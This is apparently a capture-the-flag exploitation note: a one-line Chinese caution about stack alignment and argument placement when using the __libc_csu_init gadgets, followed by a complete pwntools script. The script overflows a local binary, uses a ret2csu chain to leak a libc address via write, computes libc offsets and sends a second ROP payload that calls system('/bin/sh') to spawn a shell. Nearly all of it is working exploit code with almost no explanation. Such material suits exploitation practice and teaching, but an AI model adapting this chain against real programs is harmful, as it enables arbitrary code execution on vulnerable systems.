


> [!CAUTION]
> 注意csu init利用时的栈平衡以及相对应的参数应该怎么放




```python
from pwn import *

context.arch='amd64'
# context.arch='i386'
context.os='linux'
context.log_level='debug'

p=process('./d')
e=ELF('./d')

csu_one=0x4006AA
csu_two=0x400690
rdi=0x00000000004006b3
p.recvuntil(b'Input:\n')
payload=cyclic(0x80)+p64(0)+p64(csu_one)
payload+=p64(0)+p64(1)+p64(e.got['write'])+p64(0x10)+p64(e.got['write'])+p64(1)
payload+=p64(rdi)+p64(1)+p64(csu_two)+p64(0)*7+p64(e.symbols['main'])
p.sendline(payload)
leak=u64(p.recv(6).ljust(8,b'\x00'))
print(hex(leak))
p.recvuntil(b'Input:\n')
base=leak-0xf72b0
system_addr=base+0x45390
binsh=base+0x18cd57
payload=cyclic(0x80)+p64(0)+p64(rdi)+p64(binsh)+p64(system_addr)
p.sendline(payload)

p.interactive()

```